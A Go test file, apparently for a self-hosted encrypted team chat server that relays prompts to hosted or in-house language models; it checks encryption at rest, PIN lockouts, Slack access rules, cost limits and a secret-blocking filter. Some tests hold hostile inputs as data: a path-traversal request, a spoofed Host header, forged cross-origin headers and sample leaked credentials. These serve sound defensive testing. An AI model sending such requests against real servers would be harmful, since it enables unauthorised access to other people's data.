package cli

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"
)

// chatFakeSlack is a workspace of a few people.
type chatFakeSlack struct {
	mu      sync.Mutex
	people  map[string]chatKnown // by ID
	guests  map[string]bool
	gone    map[string]bool
	channel []string
	sent    map[string][]string
}

func (f *chatFakeSlack) userActive(id string) (bool, bool, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	_, known := f.people[id]
	return known && !f.gone[id], f.guests[id], nil
}
func (f *chatFakeSlack) memberIDs(string) ([]string, error) { return f.channel, nil }
func (f *chatFakeSlack) byEmail(email string) (string, string) {
	f.mu.Lock()
	defer f.mu.Unlock()
	for id, one := range f.people {
		if one.Email == email {
			return id, one.Name
		}
	}
	return "", ""
}
func (f *chatFakeSlack) byID(id string) (string, string) {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.people[id].Email, f.people[id].Name
}
func (f *chatFakeSlack) dm(user, text string) (string, string, error) {
	f.mu.Lock()
	defer f.mu.Unlock()
	f.sent[user] = append(f.sent[user], text)
	return "", "", nil
}
func (f *chatFakeSlack) told(user string) string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return strings.Join(f.sent[user], "\n")
}

// chatFakeModels is OpenRouter: each request is kept, and answered by
// reply.
type chatFakeModels struct {
	*httptest.Server
	mu    sync.Mutex
	asked []map[string]any
	reply func(ask map[string]any, w http.ResponseWriter, r *http.Request)
}

func (f *chatFakeModels) count() int {
	f.mu.Lock()
	defer f.mu.Unlock()
	return len(f.asked)
}
func (f *chatFakeModels) all() string {
	f.mu.Lock()
	defer f.mu.Unlock()
	data, _ := json.Marshal(f.asked)
	return string(data)
}

const chatTestModel = "or:anthropic/claude-sonnet-9"

// chatStream writes chunks of a streamed answer, and what it cost.
func chatStream(w http.ResponseWriter, cost float64, pieces ...string) {
	w.Header().Set("Content-Type", "text/event-stream")
	fmt.Fprint(w, ": OPENROUTER PROCESSING\n\n")
	for _, piece := range pieces {
		data, _ := json.Marshal(map[string]any{"id": "gen-1", "model": "m", "choices": []any{map[string]any{"delta": map[string]any{"content": piece}}}})
		fmt.Fprintf(w, "data: %s\n\n", data)
		w.(http.Flusher).Flush()
	}
	fmt.Fprint(w, `data: {"id":"gen-1","choices":[{"delta":{},"finish_reason":"stop"}]}`+"\n\n")
	fmt.Fprintf(w, `data: {"id":"gen-1","choices":[],"usage":{"prompt_tokens":100,"completion_tokens":20,"cost":%g}}`+"\n\ndata: [DONE]\n\n", cost)
}

// chatWorld is a chat with its own folder, people, and models.
type chatWorld struct {
	t      *testing.T
	s      *chatServer
	page   *httptest.Server
	slack  *chatFakeSlack
	models *chatFakeModels
	log    *lockedBuffer
}

type lockedBuffer struct {
	mu sync.Mutex
	b  bytes.Buffer
}

func (l *lockedBuffer) Write(p []byte) (int, error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.Write(p)
}
func (l *lockedBuffer) String() string {
	l.mu.Lock()
	defer l.mu.Unlock()
	return l.b.String()
}

func newChatWorld(t *testing.T) *chatWorld {
	t.Helper()
	t.Setenv("HI_CHAT_DIR", t.TempDir())
	saved := chatKDFNow
	chatKDFNow = chatKDF{Memory: 19 << 10, Passes: 2, Threads: 1}
	t.Cleanup(func() { chatKDFNow = saved })
	if err := chatMakeServerKey(); err != nil {
		t.Fatal(err)
	}
	w := &chatWorld{t: t, log: &lockedBuffer{}, slack: &chatFakeSlack{guests: map[string]bool{}, gone: map[string]bool{}, sent: map[string][]string{}, people: map[string]chatKnown{
		"U0ANNA0001": {Email: "anna@example.com", Slack: "U0ANNA0001", Name: "Anna"},
		"U0BOB00001": {Email: "bob@example.com", Slack: "U0BOB00001", Name: "Bob"},
		"U0GUEST001": {Email: "guest@example.net", Slack: "U0GUEST001", Name: "Guest"},
	}}}
	w.slack.guests["U0GUEST001"] = true
	savedSlack := chatSlackNow
	chatSlackNow = func() chatSlack { return w.slack }
	t.Cleanup(func() { chatSlackNow = savedSlack })
	w.models = &chatFakeModels{reply: func(_ map[string]any, w http.ResponseWriter, _ *http.Request) {
		chatStream(w, 0.01, "Hello ", "there.")
	}}
	w.models.Server = httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/key" {
			io.WriteString(rw, `{"data":{}}`)
			return
		}
		if r.URL.Path == "/models" {
			io.WriteString(rw, `{"data":[
				{"id":"anthropic/claude-sonnet-9","name":"Anthropic: Claude Sonnet 9","created":2,"context_length":200000,"architecture":{"input_modalities":["text","image"],"output_modalities":["text"]},"pricing":{"prompt":"0.000002","completion":"0.00001"},"supported_parameters":["tools"]},
				{"id":"qwen/qwen4-small","name":"Qwen: Small","created":1,"context_length":100000,"architecture":{"input_modalities":["text"],"output_modalities":["text"]},"pricing":{"prompt":"0.0000001","completion":"0.0000001"},"supported_parameters":["tools"]}]}`)
			return
		}
		var ask map[string]any
		json.NewDecoder(r.Body).Decode(&ask)
		w.models.mu.Lock()
		if r.URL.Path == "/chat/completions" {
			w.models.asked = append(w.models.asked, ask)
		}
		reply := w.models.reply
		w.models.mu.Unlock()
		reply(ask, rw, r)
	}))
	t.Cleanup(w.models.Close)
	savedURL, savedKey := chatOpenRouterURL, chatOpenRouterKey
	chatOpenRouterURL = func() string { return w.models.URL }
	chatOpenRouterKey = func(chatConfig) (string, error) { return "sk-test", nil }
	t.Cleanup(func() { chatOpenRouterURL, chatOpenRouterKey = savedURL, savedKey })
	w.set(func(c *chatConfig) { c.On, c.Who = true, chatWhoWorkspace })
	w.s = newChatServer(w.log)
	w.page = httptest.NewServer(w.s)
	t.Cleanup(w.page.Close)
	return w
}

func (w *chatWorld) set(change func(*chatConfig)) {
	w.t.Helper()
	if _, err := changeChatConfig(func(c *chatConfig) error { change(c); return nil }); err != nil {
		w.t.Fatal(err)
	}
}

func (w *chatWorld) answers(reply func(ask map[string]any, w http.ResponseWriter, r *http.Request)) {
	w.models.mu.Lock()
	defer w.models.mu.Unlock()
	w.models.reply = reply
}

// login is a signed-in client, without the PIN.
func (w *chatWorld) login(slackID string) *chatClient {
	w.t.Helper()
	known := chatKnownBySlack(slackID)
	person, err := chatPersonFor(known.Email, known.Slack, known.Name)
	if err != nil {
		w.t.Fatal(err)
	}
	token, err := chatNewSession(person.ID, "test")
	if err != nil {
		w.t.Fatal(err)
	}
	return &chatClient{url: w.page.URL, token: token, http: w.page.Client()}
}

// opened is a client with its PIN chosen and its chats open.
func (w *chatWorld) opened(slackID string) *chatClient {
	w.t.Helper()
	c := w.login(slackID)
	me, err := c.me(context.Background())
	if err != nil {
		w.t.Fatal(err)
	}
	if _, err := c.choose(context.Background(), me, "482913"); err != nil {
		w.t.Fatal(err)
	}
	return c
}

func chatQuestion(run, model, text string) map[string]any {
	return map[string]any{"run": run, "chat": "chat0000001", "model": model, "messages": []any{map[string]any{"role": "user", "content": text}}}
}

func chatEventText_(events []chatEvent) string {
	var b strings.Builder
	for _, event := range events {
		if event.T == chatEventText {
			b.WriteString(event.D)
		}
	}
	return b.String()
}

func chatStatus(err error) int {
	var answer chatAnswerError
	if errors.As(err, &answer) {
		return answer.status
	}
	return 0
}

// eventually waits for something that happens beside the test.
func chatEventually(t *testing.T, what string, is func() bool) {
	t.Helper()
	for range 400 {
		if is() {
			return
		}
		time.Sleep(10 * time.Millisecond)
	}
	t.Fatalf("this never came: %s", what)
}

// A chat is asked, answered, kept, and read again; the server's folder
// and log hold no word of it.
func TestChatKeepsNoWordInTheClear(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	const marker = "XYLOPHONE"
	w.answers(func(_ map[string]any, rw http.ResponseWriter, _ *http.Request) {
		chatStream(rw, 0.01, "The ", marker, " is a percussion instrument.")
	})
	c := w.opened("U0ANNA0001")
	events, err := c.ask(ctx, chatQuestion("run00000001", chatTestModel, "What is a "+marker+"?"), nil)
	if err != nil || !strings.Contains(chatEventText_(events), marker) {
		t.Fatalf("%v %v", err, events)
	}
	document := chatDocument{V: 1, Head: "m2", Messages: map[string]*chatMessage{"m2": {ID: "m2", Role: "assistant", Parts: []chatMessagePart{{T: "text", Text: chatEventText_(events)}}}}}
	rev, err := c.save(ctx, "chat", "chat0000001", "", document)
	if err != nil {
		t.Fatal(err)
	}
	if err := c.call(ctx, http.MethodPost, "/api/runs/run00000001/saved", map[string]any{}, nil); err != nil {
		t.Fatal(err)
	}
	// An error, and an answer nobody waits for, say nothing either.
	w.answers(func(_ map[string]any, rw http.ResponseWriter, _ *http.Request) {
		rw.WriteHeader(http.StatusBadGateway)
		io.WriteString(rw, `{"error":{"message":"bad `+marker+`"}}`)
	})
	if events, err := c.ask(ctx, chatQuestion("run00000002", chatTestModel, marker), nil); err != nil || events[0].T != chatEventError {
		t.Fatal(err, events)
	}
	saved := chatAckWait
	chatAckWait = 10 * time.Millisecond
	defer func() { chatAckWait = saved }()
	w.answers(func(_ map[string]any, rw http.ResponseWriter, _ *http.Request) { chatStream(rw, 0, marker) })
	if err := c.call(ctx, http.MethodPost, "/api/runs", chatQuestion("run00000003", chatTestModel, marker), nil); err != nil {
		t.Fatal(err)
	}
	inbox := chatItemPath(c.person, chatInbox, "run00000003")
	chatEventually(t, "the answer in the inbox", func() bool { _, err := os.Stat(inbox); return err == nil })
	files := 0
	filepath.WalkDir(chatDir(), func(path string, entry fs.DirEntry, err error) error {
		if err == nil && entry.Type().IsRegular() {
			files++
			if data, _ := os.ReadFile(path); bytes.Contains(data, []byte(marker)) {
				t.Errorf("%s has a word of the chat", path)
			}
		}
		return nil
	})
	if files < 6 {
		t.Fatalf("only %d files were looked at", files)
	}
	if strings.Contains(w.log.String(), marker) {
		t.Errorf("the log has a word of the chat: %s", w.log)
	}
	var again chatDocument
	if got, err := c.load(ctx, "chat", "chat0000001", &again); err != nil || got != rev || again.branch()[0].text() != chatEventText_(events) && !strings.Contains(again.branch()[0].text(), marker) {
		t.Fatalf("%v %q %q %+v", err, got, rev, again)
	}
	// The answer in the inbox opens with the chat key alone.
	me, _ := c.me(ctx)
	opened, err := c.open(ctx, me, "482913")
	if err != nil {
		t.Fatal(err)
	}
	private, err := chatOpen(c.key, opened.Private, chatAbout(c.person, "key", "private"))
	if err != nil {
		t.Fatal(err)
	}
	key, err := chatPrivateKey(private)
	if err != nil {
		t.Fatal(err)
	}
	box, _ := os.ReadFile(inbox)
	plain, err := chatOpenSealed(key, box, chatAbout(c.person, chatInbox, "run00000003"))
	if err != nil || !bytes.Contains(plain, []byte(marker)) {
		t.Fatalf("%v %s", err, plain)
	}
}

func TestChatPeopleAreApart(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	anna, bob := w.opened("U0ANNA0001"), w.opened("U0BOB00001")
	if _, err := anna.save(ctx, "chat", "chat0000001", "", chatDocument{}); err != nil {
		t.Fatal(err)
	}
	if _, err := bob.load(ctx, "chat", "chat0000001", &chatDocument{}); chatStatus(err) != http.StatusNotFound {
		t.Errorf("Bob got Anna's chat: %v", err)
	}
	// Nor her answers while they are written.
	hold := make(chan struct{})
	defer close(hold)
	w.answers(func(_ map[string]any, rw http.ResponseWriter, r *http.Request) {
		select {
		case <-hold:
		case <-r.Context().Done():
		}
	})
	if err := anna.call(ctx, http.MethodPost, "/api/runs", chatQuestion("run00000001", chatTestModel, "hi"), nil); err != nil {
		t.Fatal(err)
	}
	for _, path := range []string{"/api/runs/run00000001", "/api/inbox/run00000001"} {
		if err := bob.call(ctx, http.MethodGet, path, nil, nil); chatStatus(err) != http.StatusNotFound {
			t.Errorf("%s: %v", path, err)
		}
	}
	if err := bob.call(ctx, http.MethodPost, "/api/runs/run00000001/stop", map[string]any{}, nil); chatStatus(err) != http.StatusNotFound {
		t.Errorf("Bob stopped Anna's answer: %v", err)
	}
	if err := anna.call(ctx, http.MethodPost, "/api/runs/run00000001/stop", map[string]any{}, nil); err != nil {
		t.Error(err)
	}
	// A box moved to another person, or another chat, doesn't open.
	box, _ := os.ReadFile(chatItemPath(anna.person, "chat", "chat0000001"))
	if _, err := chatOpen(anna.key, box, chatAbout(anna.person, "chat", "chat0000002")); err == nil {
		t.Error("a box opened as another chat")
	}
}

// Someone with an email and the right PIN, but no login, gets nothing,
// and doesn't lock its owner out.
func TestChatPINNeedsTheLogin(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	anna := w.opened("U0ANNA0001")
	stranger := &chatClient{url: w.page.URL, token: "made up", http: w.page.Client()}
	person, _ := loadChatPerson(anna.person)
	auth, _ := chatStretchPIN("482913", person.Lock.Salt, person.Lock.KDF)
	for range 8 {
		if err := stranger.call(ctx, http.MethodPost, "/api/open", map[string]any{"auth": auth}, nil); chatStatus(err) != http.StatusUnauthorized {
			t.Fatalf("%v", err)
		}
	}
	if person, _ := loadChatPerson(anna.person); person.Tries != 0 || !person.Wait.IsZero() {
		t.Errorf("a stranger's tries counted: %+v", person)
	}
}

func TestChatWrongPINsMakeAWait(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	anna := w.opened("U0ANNA0001")
	second := w.login("U0ANNA0001")
	me, _ := second.me(ctx)
	if me.Open {
		t.Fatal("a new sign-in is open without the PIN")
	}
	if err := second.call(ctx, http.MethodGet, "/api/items/meta", nil, nil); chatStatus(err) != http.StatusLocked {
		t.Fatalf("%v", err)
	}
	for i := range chatPINTries {
		_, err := second.open(ctx, me, fmt.Sprintf("00000%d", i))
		want := http.StatusForbidden
		if i == chatPINTries-1 {
			want = http.StatusTooManyRequests
		}
		if chatStatus(err) != want {
			t.Fatalf("try %d: %v", i, err)
		}
	}
	if _, err := second.open(ctx, me, "482913"); chatStatus(err) != http.StatusTooManyRequests {
		t.Fatalf("the right PIN counted during the wait: %v", err)
	}
	chatEventually(t, "the DM", func() bool { return strings.Contains(w.slack.told("U0ANNA0001"), "wrong PINs") })
	// Who has the chats open goes on.
	if _, err := anna.chats(ctx); err != nil {
		t.Error(err)
	}
	person, _ := loadChatPerson(anna.person)
	auth, _ := chatStretchPIN("482913", person.Lock.Salt, person.Lock.KDF)
	later := person.Wait.Add(time.Second)
	for range chatPINTries {
		person, _, _ = chatTryPIN(anna.person, randomBytes(32), later)
	}
	if wait := person.Wait.Sub(later); wait < 29*time.Minute || wait > 31*time.Minute {
		t.Errorf("the second wait is %s", wait)
	}
	if _, _, err := chatTryPIN(anna.person, auth, person.Wait.Add(time.Second)); err != nil {
		t.Errorf("after the wait: %v", err)
	}
}

func TestChatRecoveryKey(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	c := w.login("U0ANNA0001")
	me, _ := c.me(ctx)
	recovery, err := c.choose(ctx, me, "482913")
	if err != nil {
		t.Fatal(err)
	}
	key := c.key
	if _, err := c.save(ctx, "chat", "chat0000001", "", chatDocument{Head: "x"}); err != nil {
		t.Fatal(err)
	}
	// Forgotten: another sign-in, and the 24 words.
	again := w.login("U0ANNA0001")
	auth, lock := chatRecoveryKeys(recovery)
	var got struct {
		Key []byte `json:"key"`
	}
	if err := again.call(ctx, http.MethodPost, "/api/recover", map[string]any{"auth": randomBytes(32)}, nil); chatStatus(err) != http.StatusForbidden {
		t.Fatalf("a wrong recovery key: %v", err)
	}
	if err := again.call(ctx, http.MethodPost, "/api/recover", map[string]any{"auth": auth}, &got); err != nil {
		t.Fatal(err)
	}
	opened, err := chatOpen(lock, got.Key, chatAbout(c.person, "key", "recovery"))
	if err != nil || !bytes.Equal(opened, key) {
		t.Fatalf("%v", err)
	}
	var start struct {
		Salt []byte  `json:"salt"`
		Part []byte  `json:"part"`
		KDF  chatKDF `json:"kdf"`
	}
	if err := again.call(ctx, http.MethodPost, "/api/pin/new", map[string]any{}, &start); err != nil {
		t.Fatal(err)
	}
	newAuth, wrap := chatStretchPIN("771204", start.Salt, start.KDF)
	locked, _ := chatLock(chatPINLock(wrap, start.Part), opened, chatAbout(c.person, "key", "pin"))
	if err := again.call(ctx, http.MethodPost, "/api/pin", chatNewPIN{Auth: newAuth, Key: locked}, nil); err == nil {
		t.Fatal("a new PIN was set without any proof")
	}
	if err := again.call(ctx, http.MethodPost, "/api/pin", chatNewPIN{Auth: newAuth, Key: locked, RecoveryAuth: auth}, nil); err != nil {
		t.Fatal(err)
	}
	third := w.login("U0ANNA0001")
	me, _ = third.me(ctx)
	if _, err := third.open(ctx, me, "482913"); err == nil {
		t.Error("the old PIN still opens the chats")
	}
	if _, err := third.open(ctx, me, "771204"); err != nil {
		t.Fatal(err)
	}
	if _, err := third.load(ctx, "chat", "chat0000001", &chatDocument{}); err != nil {
		t.Error(err)
	}
	// The session that was open with the old PIN has ended.
	if _, err := c.chats(ctx); chatStatus(err) != http.StatusUnauthorized {
		t.Errorf("%v", err)
	}
}

// The PIN counts for twelve hours, and Lock now ends it.
func TestChatSessionEnds(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	c := w.opened("U0ANNA0001")
	me, _ := c.me(ctx)
	if !me.Open || len(me.Secret) != chatKeySize || time.Until(me.Until) > chatOpenLasts {
		t.Fatalf("%+v", me)
	}
	if err := c.call(ctx, http.MethodPost, "/api/lock", map[string]any{}, nil); err != nil {
		t.Fatal(err)
	}
	if me, _ = c.me(ctx); me.Open || me.Secret != nil || !me.SetUp {
		t.Errorf("after Lock now: %+v", me)
	}
	if _, err := c.open(ctx, me, "482913"); err != nil {
		t.Fatal(err)
	}
	changeChatSession(c.token, func(s *chatSession) { s.Open = time.Now().Add(-time.Second) })
	if me, _ = c.me(ctx); me.Open || me.Secret != nil {
		t.Errorf("after twelve hours: %+v", me)
	}
	if data, _ := os.ReadFile(chatSessionsPath()); bytes.Contains(data, []byte(c.token)) {
		t.Error("the sessions' file has a token in it")
	}
}

func TestChatWhoComesIn(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	guest := w.login("U0GUEST001")
	if _, err := guest.me(ctx); err == nil {
		t.Error("a guest of the workspace came in")
	}
	bob := w.opened("U0BOB00001")
	w.slack.mu.Lock()
	w.slack.gone["U0BOB00001"] = true
	w.slack.mu.Unlock()
	w.s.door.forget() // five minutes later
	if err := bob.call(ctx, http.MethodGet, "/api/items/meta", nil, nil); chatStatus(err) != http.StatusUnauthorized {
		t.Errorf("someone who left still reads: %v", err)
	}
	w.set(func(c *chatConfig) { c.Who, c.Channel = chatWhoChannel, "C0123456" })
	w.slack.channel = []string{"U0ANNA0001"}
	if _, err := w.login("U0ANNA0001").me(ctx); err != nil {
		t.Error(err)
	}
	w.set(func(c *chatConfig) { c.Who = chatWhoAdmins })
	if _, err := w.login("U0ANNA0001").me(ctx); err == nil {
		t.Error("someone who isn't an admin came in")
	}
}

// Slack and email lead to the same person, also with a new address; an
// address that went to someone else doesn't.
func TestChatOnePersonTwoWays(t *testing.T) {
	newChatWorld(t)
	byEmail, err := chatPersonFor("Anna@Example.com", "", "Anna")
	if err != nil {
		t.Fatal(err)
	}
	both, _ := chatPersonFor("anna@example.com", "U0ANNA0001", "Anna")
	moved, _ := chatPersonFor("anna.new@example.com", "U0ANNA0001", "Anna")
	if byEmail.ID != both.ID || both.ID != moved.ID || moved.Email != "anna.new@example.com" {
		t.Errorf("%+v %+v %+v", byEmail, both, moved)
	}
	other, _ := chatPersonFor("anna@example.com", "U0OTHER001", "Other Anna")
	if other.ID == moved.ID {
		t.Fatal("someone who got Anna's old address got her chats")
	}
	if anna, _ := loadChatPerson(moved.ID); slices.Contains(anna.Emails, "anna@example.com") {
		t.Error("the old address still leads to her")
	}
	if again, _ := chatPersonFor("anna@example.com", "", ""); again.ID != other.ID {
		t.Error("by email alone, the address leads to its old owner")
	}
}

func TestChatStoreConflicts(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	c := w.opened("U0ANNA0001")
	first, err := c.save(ctx, "meta", "chat0000001", "", chatMeta{Title: "One"})
	if err != nil {
		t.Fatal(err)
	}
	second, err := c.save(ctx, "meta", "chat0000001", first, chatMeta{Title: "Two"})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := c.save(ctx, "meta", "chat0000001", first, chatMeta{Title: "Three"}); chatStatus(err) != http.StatusConflict {
		t.Errorf("a change on an older copy: %v", err)
	}
	if err := c.call(ctx, http.MethodDelete, "/api/items/meta/chat0000001", map[string]any{}, nil); err != nil {
		t.Fatal(err)
	}
	if _, err := c.save(ctx, "meta", "chat0000001", second, chatMeta{Title: "Four"}); chatStatus(err) != http.StatusConflict {
		t.Errorf("a change to a deleted chat: %v", err)
	}
	response, _ := c.request(ctx, http.MethodPut, "/api/items/meta/chat0000002", strings.NewReader(strings.Repeat("plain text ", 10)), "")
	if response.StatusCode != http.StatusBadRequest {
		t.Errorf("something unlocked was kept: %s", response.Status)
	}
	for _, path := range []string{"/api/items/meta/..%2f..%2fperson", "/api/items/person/chat0000001", "/api/items/inbox/chat0000001"} {
		if err := c.call(ctx, http.MethodGet, path, nil, nil); chatStatus(err) != http.StatusNotFound {
			t.Errorf("%s: %v", path, err)
		}
	}
}

// A browser's request comes from the chat's own page; an app beside it
// under the domain is the same site, and isn't it.
func TestChatChangesComeFromItsPage(t *testing.T) {
	w := newChatWorld(t)
	person, _ := chatPersonFor("anna@example.com", "U0ANNA0001", "Anna")
	token, _ := chatNewSession(person.ID, "")
	ask := func(method, path string, headers map[string]string) int {
		r := httptest.NewRequest(method, "http://127.0.0.1:1985"+path, strings.NewReader("{}"))
		r.Header.Set("Content-Type", "application/json")
		r.AddCookie(&http.Cookie{Name: chatCookie, Value: token})
		for name, value := range headers {
			r.Header.Set(name, value)
			if name == "Host" {
				r.Host = value
			}
		}
		answer := httptest.NewRecorder()
		w.s.ServeHTTP(answer, r)
		return answer.Code
	}
	if code := ask("POST", "/api/pin/new", map[string]string{"Origin": "http://127.0.0.1:1985"}); code != http.StatusOK {
		t.Errorf("the page itself: %d", code)
	}
	for _, headers := range []map[string]string{
		{},
		{"Origin": "https://wiki.example.com"},
		{"Origin": "null"},
		{"Origin": "http://127.0.0.1:1985", "Sec-Fetch-Site": "same-site"},
	} {
		if code := ask("POST", "/api/pin/new", headers); code != http.StatusForbidden {
			t.Errorf("%v: %d", headers, code)
		}
	}
	if code := ask("GET", "/api/me", map[string]string{"Sec-Fetch-Site": "same-site"}); code != http.StatusForbidden {
		t.Errorf("a neighbour's read: %d", code)
	}
	if code := ask("GET", "/api/me", map[string]string{"Host": "evil.example.net"}); code != http.StatusMisdirectedRequest {
		t.Errorf("another name that points here: %d", code)
	}
}

func TestChatSlackTicket(t *testing.T) {
	w := newChatWorld(t)
	first, _ := chatNewTicket("U0ANNA0001")
	second, _ := chatNewTicket("U0ANNA0001")
	use := func(ticket string) *http.Response {
		r, _ := http.NewRequest(http.MethodPost, w.page.URL+"/api/ticket", strings.NewReader(`{"ticket":"`+ticket+`"}`))
		r.Header.Set("Content-Type", "application/json")
		r.Header.Set("Origin", w.page.URL)
		response, err := w.page.Client().Do(r)
		if err != nil {
			t.Fatal(err)
		}
		response.Body.Close()
		return response
	}
	if response := use(first); response.StatusCode != http.StatusForbidden {
		t.Errorf("an older ticket: %s", response.Status)
	}
	response := use(second)
	if response.StatusCode != http.StatusOK || len(response.Cookies()) != 1 || !response.Cookies()[0].HttpOnly || response.Cookies()[0].SameSite != http.SameSiteStrictMode {
		t.Fatalf("%s %v", response.Status, response.Cookies())
	}
	session, ok := chatFindSession(response.Cookies()[0].Value)
	if !ok || session.open() {
		t.Errorf("a ticket opened the chats without the PIN: %+v", session)
	}
	if response := use(second); response.StatusCode != http.StatusForbidden {
		t.Errorf("a ticket was good twice: %s", response.Status)
	}
	if data, _ := os.ReadFile(chatSessionsPath()); bytes.Contains(data, []byte(second)) {
		t.Error("the file has a ticket in it")
	}
}

func TestChatSecretsStopAMessage(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	c := w.opened("U0ANNA0001")
	secret := "sk-ant-" + strings.Repeat("a1B2", 8)
	_, err := c.ask(ctx, chatQuestion("run00000001", chatTestModel, "Why does "+secret+" fail?"), nil)
	var answer chatAnswerError
	if !errors.As(err, &answer) || answer.status != http.StatusUnprocessableEntity || answer.body["stops"] != true {
		t.Fatalf("%v", err)
	}
	if w.models.count() != 0 {
		t.Fatal("it was sent")
	}
	log, _ := os.ReadFile(chatFilterLogPath())
	if !bytes.Contains(log, []byte("an API key")) || bytes.Contains(log, []byte(secret)) {
		t.Errorf("the filter's log: %s", log)
	}
	for text, stops := range map[string]bool{
		"password = os.environ['DB_PASSWORD']":                                 false,
		"What makes a good password: length or symbols?":                       false,
		"DB_PASSWORD=Tr0ub4dor3xyz99":                                          true,
		"postgres://app:hunter2hunter@db.example.com/x":                        true,
		"-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----": true,
		"token: your_token_goes_here":                                          false,
		"The token count is 4096 tokens.":                                      false,
	} {
		if found := len(chatSecrets(text)) > 0; found != stops {
			t.Errorf("%q: %v", text, chatSecrets(text))
		}
	}
	// The org's own rule warns, and lets it go once the writer says so.
	w.set(func(c *chatConfig) { c.Rules = []chatRule{{Name: "a project's name", Words: []string{"Örnen"}}} })
	ask := chatQuestion("run00000002", chatTestModel, "When is örnen done?")
	if _, err := c.ask(ctx, ask, nil); !errors.As(err, &answer) || answer.body["stops"] != false {
		t.Fatalf("%v", err)
	}
	ask["accept"] = true
	if _, err := c.ask(ctx, ask, nil); err != nil {
		t.Fatal(err)
	}
}

func TestChatLimits(t *testing.T) {
	w := newChatWorld(t)
	ctx := context.Background()
	c := w.opened("U0ANNA0001")
	w.answers(func(_ map[string]any, rw http.ResponseWriter, _ *http.Request) { chatStream(rw, 21, "ok") })
	for i := range 2 {
		if _, err := c.ask(ctx, chatQuestion(fmt.Sprintf("run0000000%d", i), chatTestModel, "hi"), nil); err != nil {
			t.Fatalf("answer %d: %v", i, err)
		}
	}
	if _, err := c.ask(ctx, chatQuestion("run00000009", chatTestModel, "hi"), nil); chatStatus(err) != http.StatusPaymentRequired {
		t.Fatalf("over $40: %v", err)
	}
	told := w.slack.told("U0ANNA0001")
	if strings.Count(told, "You have used $21.00 of your $40.00") != 1 || strings.Count(told, "are off for you") != 1 {
		t.Errorf("the DMs: %s", told)
	}
	// Their own limit goes before everyone's, from the next message.
	more := 100.0
	w.set(func(config *chatConfig) { config.People = map[string]chatLimits{c.person: {Stop: &more}} })
	if _, err := c.ask(ctx, chatQuestion("run00000010", chatTestModel, "hi"), nil); err != nil {
		t.Fatal(err)
	}
	// The whole chat's.
	all := 60.0
	w.set(func(config *chatConfig) { config.All.Stop = &all })
	if err := chatMayCall(mustChatConfig(t), "someoneelse", false, time.Now()); err == nil {
		t.Error("everyone's stop limit doesn't stop")
	}
	if err := chatMayCall(mustChatConfig(t), c.person, true, time.Now()); err != nil {
		t.Errorf("the org's own models stopped: %v", err)
	}
	if _, stop := (chatConfig{}).limitsOf("x"); stop != 40 {
		t.Errorf("the start value is %v", stop)
	}
}

func mustChatConfig(t *testing.T) chatConfig {
	t.Helper()
	config, ok := loadChatConfig()
	if !ok {
		t.Fatal("no chat.json")
	}
	return config
}

// One of the org's own models answers in the chat at no cost; when it is
// down, nothing goes to OpenRouter by itself.
func TestChatOwnModelStaysHere(t *testing.T) {
	et := newEndpointTest(t)
	w := newChatWorld(t)
	w.set(func(c *chatConfig) { c.Models = []string{"anthropic/claude-sonnet-9"} })
	ctx := context.Background()
	c := w.opened("U0ANNA0001")
	et.mu.Lock()
	et.answer = func(rw http.ResponseWriter, _ map[string]any) { chatStream(rw, 0, "From here.") }
	et.mu.Unlock()
	secret := "sk-ant-" + strings.Repeat("a1B2", 8)
	events, err := c.ask(ctx, chatQuestion("run00000001", "own:dgx/qwen4-35b-a3b", "Is "+secret+" valid?"), nil)
	if err != nil || chatEventText_(events) != "From here." {
		t.Fatalf("%v %+v", err, events)
	}
	models := loadServerModels()
	models.Endpoints[0].URL = "http://127.0.0.1:1/v1"
	models.Endpoints[0].Models[0].Is = "qwen/qwen4-small"
	if err := saveServerModels(models); err != nil {
		t.Fatal(err)
	}
	for i := range 2 { // found down, and known to be
		events, err = c.ask(ctx, chatQuestion(fmt.Sprintf("run0000001%d", i), "own:dgx/qwen4-35b-a3b", "And now?"), nil)
		if err != nil || events[0].T != chatEventError || events[0].Why != "down" {
			t.Fatalf("%v %+v", err, events)
		}
		if instead, _ := events[0].Data.(map[string]any); instead["instead"] != "or:qwen/qwen4-small" {
			t.Errorf("no way on is offered: %+v", events[0])
		}
	}
	if m, err := chatFindModel(ctx, mustChatConfig(t), "or:qwen/qwen4-small"); err != nil || m.Name != "Small" {
		t.Errorf("what is offered can't be used: %v", err)
	}
	if w.models.count() != 0 || len(et.gotOR) != 0 {
		t.Error("the message went to OpenRouter")
	}
	uses := chatUses(time.Now())
	if len(uses) != 1 || !uses[0].Own || uses[0].USD != 0 || uses[0].In != 100 {
		t.Errorf("%+v", uses)
	}
	if spent, _, tokens := chatSpent(c.person, time.Now()); spent != 0 || tokens != 120 {
		t.Errorf("%v %v", spent, tokens)
	}
	w.set(func(c *chatConfig) { c.OwnTokens = 100 })
	if err := chatMayCall(mustChatConfig(t), c.person, true, time.Now()); err == nil {
		t.Error("the tokens a day don't stop")
	}
}

// Two of an endpoint's slots are the chat's: apps' work never takes them.
func TestChatHasSlotsOfItsOwn(t *testing.T) {
	newEndpointTest(t)
	w := newChatWorld(t)
	e := serverEndpoint{Name: "lab", AtOnce: 4}
	var held []func()
	take := func(who int) error {
		ctx, cancel := context.WithTimeout(context.Background(), 60*time.Millisecond)
		defer cancel()
		release, err := endpointAcquireFor(ctx, e, who)
		if err == nil {
			held = append(held, release)
		}
		return err
	}
	for i, one := range []struct {
